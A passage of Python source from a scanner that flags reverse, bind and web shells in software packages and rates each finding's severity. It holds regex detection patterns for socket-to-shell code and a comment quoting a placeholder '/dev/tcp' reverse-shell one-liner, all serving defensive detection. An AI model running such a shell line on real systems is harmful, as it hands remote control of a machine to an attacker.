    def whole(node: Any, words: re.Pattern | None, depth: int = 0) -> bool:
        if node is None or depth > 12:
            return False
        kind, raw = node.type, textread.text(node)
        if kind in ("identifier", "attribute") and is_held(node, raw) or words is not None and kind == "attribute" and words.search(raw):
            return True
        deeper = depth + 1
        if kind == "attribute":
            return whole(node.child_by_field_name("object"), words, deeper) and textread.text(node.child_by_field_name("attribute")) in ("text", "body", "data", "query", "path", "content")
        if kind in ("parenthesized_expression", "await", "boolean_operator", "conditional_expression"):
            return any(whole(kid, words, deeper) for kid in node.named_children)
        if kind == "subscript":
            return whole(node.child_by_field_name("value"), words, deeper)
        if kind == "string":  # an f-string that is nothing but the value
            parts = [kid for kid in node.children if kid.type not in ("string_start", "string_end")]
            return len(parts) == 1 and parts[0].type == "interpolation" and any(whole(kid, words, deeper) for kid in parts[0].named_children)
        if kind == "binary_operator":  # `cmd + " 2>&1"`, `data += part`
            return whole(node.child_by_field_name("left"), words, deeper)
        if kind == "call":
            function, given = node.child_by_field_name("function"), _arguments(node)
            if function is not None and function.type == "attribute":
                method = textread.text(function.child_by_field_name("attribute"))
                if words is None and method in _PY_RECEIVES and "stdin" not in textread.text(function):
                    return True
                if method in _PY_KEEPS and whole(function.child_by_field_name("object"), words, deeper):
                    return True
            name = textread.py_dotted(function, aliases) or ""
            return name in _PY_PASSES and bool(given) and whole(given[0], words, deeper)
        return False

    functions = {textread.text(node.child_by_field_name("name")): node for node in textparse.walk(root) if node.type == "function_definition"}

    def is_command(node: Any, words: re.Pattern | None, line: bool) -> bool:
        if node.type == "identifier" and textread.text(node) in assigned and not is_held(node, textread.text(node)):
            node = assigned[textread.text(node)]
        if node.type in ("list", "tuple"):
            kids = node.named_children
            if kids and _is_shell(value(kids[0])):
                return any(re.fullmatch(r"-\w*c|/[cCkK]|-Command", value(flag)) and whole(kid, words) for flag, kid in itertools.pairwise(kids[1:]))
            return bool(kids) and all(whole(kid.named_children[0] if kid.type == "list_splat" else kid, words) for kid in kids)
        return whole(node, words) if line or node.type != "string" else False

    def flows(words: re.Pattern | None) -> int | None:
        held.clear()
        if words is not None:
            for name, right in framed:
                keep(right, name)
        for _round in range(5):
            before = len(held)
            for left, right in pairs:
                if whole(right, words):
                    for part in left.split(","):
                        keep(right, part.strip(" ()*"))
            for name, node in calls:  # a value given to a function of the same file
                function = functions.get(name.rpartition(".")[2])
                if function is None:
                    continue
                names = [re.split(r"[:=]", textread.text(kid))[0].strip() for kid in function.child_by_field_name("parameters").named_children]
                names = names[1:] if names[:1] == ["self"] else names
                for given, parameter in zip(_arguments(node), names, strict=False):
                    if whole(given, words):
                        held.add((function.id, parameter))
            if len(held) == before:
                break
        for name, node in calls:
            given = _arguments(node)
            if name in _PY_RUNS and given:
                line = name in _PY_SHELL_LINE or any(re.fullmatch(r"shell\s*=\s*True", textread.text(kid)) for kid in given)
                if is_command(given[0], words, line) or name in ("asyncio.create_subprocess_exec",) and _is_shell(value(given[0])) and any(
                        whole(kid, words) for kid in given[1:]):
                    return node.start_point[0]
        return None

    interpreters = []
    for name, node in calls:
        given = _arguments(node)
        if name in _PY_RUNS and given:
            first = given[0]
            if first.type == "identifier" and textread.text(first) in assigned:
                first = assigned[textread.text(first)]
            program = value(first.named_children[0]) if first.type in ("list", "tuple") and first.named_children else value(first)
            if _is_shell(program):
                interpreters.append((name, node))
    if ends:
        kind, host, row = next((end for end in ends if end[0] == "reverse"), ends[0])
        joined = any(name.rpartition(".")[2] in ("dup2", "dup") and "fileno" in textread.text(node) or name.rpartition(".")[2] == "dup2" and socket_file
                     for name, node in calls)
        over = any(re.search(r"std(?:in|out)\s*=\s*(?!subprocess|PIPE|sp\.|None)[\w.]+", textread.text(node)) and "PIPE" not in textread.text(node)
                   for _name, node in interpreters)
        if interpreters and (joined or over):
            yield kind, host, row
            return
        run = flows(None)
        if run is not None:
            yield kind, host, run
            return
        if interpreters and any(name.rpartition(".")[2] in ("sendall", "send") for name, _node in calls) and any(
                name.rpartition(".")[2] == "recv" for name, _node in calls) and re.search(r"\.stdin\.write", textread.text(root)):
            yield kind, host, row
            return
    run = flows(_PY_REQUEST)
    if run is not None:
        yield "web", "", run


# --- JavaScript ------------------------------------------------------------------------------------------------------------------

_JS_CONNECT = re.compile(r"(?:\bnet|\btls|require\(\s*[\"'`](?:node:)?(?:net|tls)[\"'`]\s*\))\s*\.\s*(?:connect|createConnection)\s*\(\s*(.{0,200})|"
                         r"\.\s*connect\s*\(\s*(.{0,200})", re.DOTALL)
_JS_NET = re.compile(r"[\"'`](?:node:)?(?:net|tls)[\"'`]|\bnet\.|process\.binding")
_JS_SPAWN = re.compile(rf"\b(?:spawn|exec|execFile|execSync|spawnSync|fork)\s*\(\s*(?:{_SH}|process\.platform|process\.env\.(?:SHELL|COMSPEC)|\w+\s*[,)])")
_JS_SOCKET = re.compile(r"(\w+)\s*=\s*(?:await\s+)?(?:new\s+)?(?:\w+\.|require\([^)]*\)\s*\.\s*)?(?:Socket|TLSSocket|connect|createConnection)\s*\(|"
                        r"createServer\s*\(\s*(?:\{[^}]*\}\s*,\s*)?(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*(\w+)")
_JS_DATA = re.compile(r"\.on\s*\(\s*[\"'`](?:data|message|line)[\"'`]\s*,\s*(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*(\w+)")
_JS_WEB = re.compile(r"(?:(?<![.\w])|\b(?:child_process|childProcess|cp)\.)(?:exec|execSync|eval)\s*\(\s*(?:String\()?(?:`\$\{)?\s*(?:\w*[rR]eq(?:uest)?|ctx)\s*\.\s*(?:query|body|params|headers|cookies)\b(?![^)`]*`\s*[^,)\s])")
_JS_WEB_NAMED = re.compile(r"(?:const|let|var)\s+(?:\{\s*(\w+)[^}]*\}|(\w+))\s*=\s*(?:\w*[rR]eq(?:uest)?|ctx)\s*\.\s*(?:query|body|params|headers|cookies)\b")
_JS_COMMENT = re.compile(r"/\*.*?\*/|(?<![:\"'`\w/])//[^\n]*", re.DOTALL)


# a server or a client of web sockets, and a text put together from the pieces of a request
_JS_WEBSOCKET = re.compile(r"(?:require\(\s*|from\s+|import\s+)[\"'`](?:ws|socket\.io(?:-client)?|websocket|isomorphic-ws)[\"'`]|\bnew\s+(?:WebSocket(?:Server)?|WebSocket\.Server)\s*\(|\bDeno\.upgradeWebSocket")
_JS_CALLER = re.compile(r"\bnew\s+WebSocket\s*\(\s*([^,)]+)")
_JS_PIECES = re.compile(r"\.on\s*\(\s*[\"'`]data[\"'`]\s*,\s*(?:async\s*)?(?:function\s*\w*\s*)?\(?\s*(\w+)\s*\)?\s*(?:=>)?\s*[({]?\s*(\w+)\s*\+=\s*(?:String\(\s*)?\1\b")


def _js_runs(name: str, code: str) -> bool:
    """Whether the text a handler is given is run as a command."""
    given = rf"(?:String\(|`\$\{{)?\s*{re.escape(name)}(?:\.toString\([^)]*\)|\.trim\(\))*\s*[,)}}]"
    named = re.search(rf"(?:const|let|var)\s+(\w+)\s*=\s*(?:String\()?{re.escape(name)}\b[^;\n]*", code)
    held = [given] + ([rf"(?:`\$\{{)?\s*{re.escape(named.group(1))}(?:\.trim\(\))?\s*[,)}}]"] if named else [])
    return any(re.search(rf"(?:(?<![.\w])|\b(?:child_process|childProcess|cp)\.|child_process[\"'`]\s*\)\.)(?:exec|execSync|eval)\s*\(\s*{one}|"
                         rf"\bspawn(?:Sync)?\s*\(\s*(?:{_SH})[\"'`]\s*,\s*\[\s*[\"'`][-/]\w+[\"'`]\s*,\s*{one.replace('[,)}}]', '')}", code) for one in held)


def _javascript(text: str) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, offset)` of a JavaScript program."""
    code = _JS_COMMENT.sub(_blank, text)
    if _JS_NET.search(code):
        spawned = _JS_SPAWN.search(code)
        sockets = "|".join({re.escape(name) for found in _JS_SOCKET.finditer(code) for name in found.groups() if name} | {"this"})
        joined = spawned is not None and re.search(
            rf"\b(?:{sockets})\s*\.\s*pipe\s*\(\s*[\w.]+\.stdin\b|\.(?:stdout|stderr)\s*\.\s*pipe\s*\(\s*(?:{sockets})\b|stdio\s*:\s*\[\s*(?:{sockets})\b", code) is not None
        handled = any(_js_runs(data.group(1), code[data.end():data.end() + 1500]) for data in _JS_DATA.finditer(code))
        if joined or handled:
            for connect in _JS_CONNECT.finditer(code):
                yield "reverse", _js_host(next(group for group in connect.groups() if group is not None), code), connect.start()
                return
            served = re.search(r"createServer\s*\(", code)
            if served is not None and not re.search(r"listen\s*\([^)]*(?:127\.0\.0\.1|localhost)", code):
                yield "bind", "", served.start()
                return
    web = _JS_WEB.search(code)
    if web is None and (named := _JS_WEB_NAMED.search(code)) is not None:
        web = named if _js_runs(named.group(1) or named.group(2), code[named.end():named.end() + 1500]) else None
    if web is None and re.search(r"[\"'`](?:node:)?https?[\"'`]", code):
        web = next((pieces for pieces in _JS_PIECES.finditer(code) if _js_runs(pieces.group(2), code[pieces.end():pieces.end() + 1500])), None)
    if web is None and _JS_WEBSOCKET.search(code):
        given = next((data for data in _JS_DATA.finditer(code) if _js_runs(data.group(1), code[data.end():data.end() + 1500])), None)
        if given is not None:
            caller = _JS_CALLER.search(code)
            if caller is None:
                web = given
            else:
                host = re.sub(r"^\w+://", "", _named(caller.group(1), code).strip("\"'`"))
                yield "reverse", re.split(r"[/:?]", host)[0], given.start()
                return
    if web is not None:
        yield "web", "", web.start()


def _js_host(arguments: str, code: str) -> str:
    named = re.search(r"host(?:name)?\s*:\s*([^,}\s]+)", arguments[:200])
    if named is not None:
        return _named(named.group(1), code)
    parts = re.split(r"\s*,\s*", arguments.split(")")[0])
    return _named(parts[1], code) if len(parts) > 1 else ""


# --- the package -----------------------------------------------------------------------------------------------------------------

def _row(text: str, offset: int) -> int:
    return text.count("\n", 0, offset)


def _in_language(place: at.Place, lang: str, text: str, meter: Any) -> Iterator[tuple[str, str, int]]:
    if lang == "python":
        root = place.source.root if place.source is not None and place.lang == "python" else textparse.parse("python", text, place.path, meter)
        yield from _python(root)
    elif lang == "javascript":
        yield from ((kind, host, _row(text, offset)) for kind, host, offset in _javascript(text))
    else:
        yield from ((kind, host, _row(text, offset)) for kind, host, offset in _foreign(lang, text))


def severity(kind: str, host: str, document: bool, testing: bool, text: str) -> str:
    """Critical for a shell given to an address that is reachable, for one that waits for any caller, and for a web shell that lies
    ready as a file; high for each of them in a skill that says it is about security testing, whose material quotes them, and for a
    script that takes the address from elsewhere. A document that leaves the address to the reader is a lesson, low, unless
    a variable holds it in a skill that is about something else. A shell to this machine itself is low."""
    if kind == "reverse":
        kind_of = at.address(host)
        if kind_of == at.LOCAL:
            return "low"
        if kind_of == at.OPEN and not re.search(rf"(?<!\w){re.escape(host.strip('${}'))}=[\"']?(?:\$\(|`)", text):
            return ("medium" if host.startswith("$") and not testing else "low") if document else "high"
    elif kind == "bind" and host and at.address(host) == at.LOCAL:
        return "low"
    elif document and (testing or kind == "web"):
        return "medium" if kind == "bind" or not testing else "low"
    return "high" if testing else "critical"


def hits(package: Package) -> Iterator[Hit]:
    """Every shell given away, once for each line."""
    seen: set[tuple[str, int]] = set()
    testing = at.about_security_testing(package)

    def new(path: str, line: int, text: str, kind: str, host: str, document: bool, whole: str = "") -> Iterator[Hit]:
        if (path, line) not in seen:
            seen.add((path, line))
            yield Hit(path, line, text.strip(), kind, host, document, severity(kind, host, document, testing, whole))

    for step in at.all_steps(package):
        place = step.place
        for kind, host in _shell_hits(step):
            yield from new(place.path, step.line, step.text, kind, host, place.document, place.text)
        inline = _inline(step)
        if inline is not None and inline[1]:
            for kind, host, _line in _in_language(at.Place(place.path, "bash", inline[1], step.line, place.document), inline[0], inline[1], package.meter):
                yield from new(place.path, step.line, step.text, kind, host, place.document, place.text)
        held = at.written_text(step)
        if held is not None and ("$_" in held or "<%" in held or "php://" in held):
            for kind, host, _line in _foreign("aspx" if "<%" in held and "Request" in held else "jsp" if "<%" in held else "php", held):
                yield from new(place.path, step.line, step.text, kind, host, place.document, place.text)
    for place in at.places(package):
        if place.lang != "bash":
            for kind, host, row in _in_language(place, place.lang, place.text, package.meter):
                yield from new(place.path, place.line(row), place.shown(row), kind, host, place.document, place.text)
            continue
        # a line whose grammar a placeholder or a broken quote ends (`bash -i >& /dev/tcp/<IP>/<PORT> 0>&1`)
        if "/dev/tcp/" in place.text or "/dev/udp/" in place.text:
            for row, line in enumerate(place.text.split("\n")):
                found = _DEV_SHELL.search(line)
                if found is not None and not _COMMENT.match(line):
                    yield from new(place.path, place.line(row), line, "reverse", found.group(1), place.document)
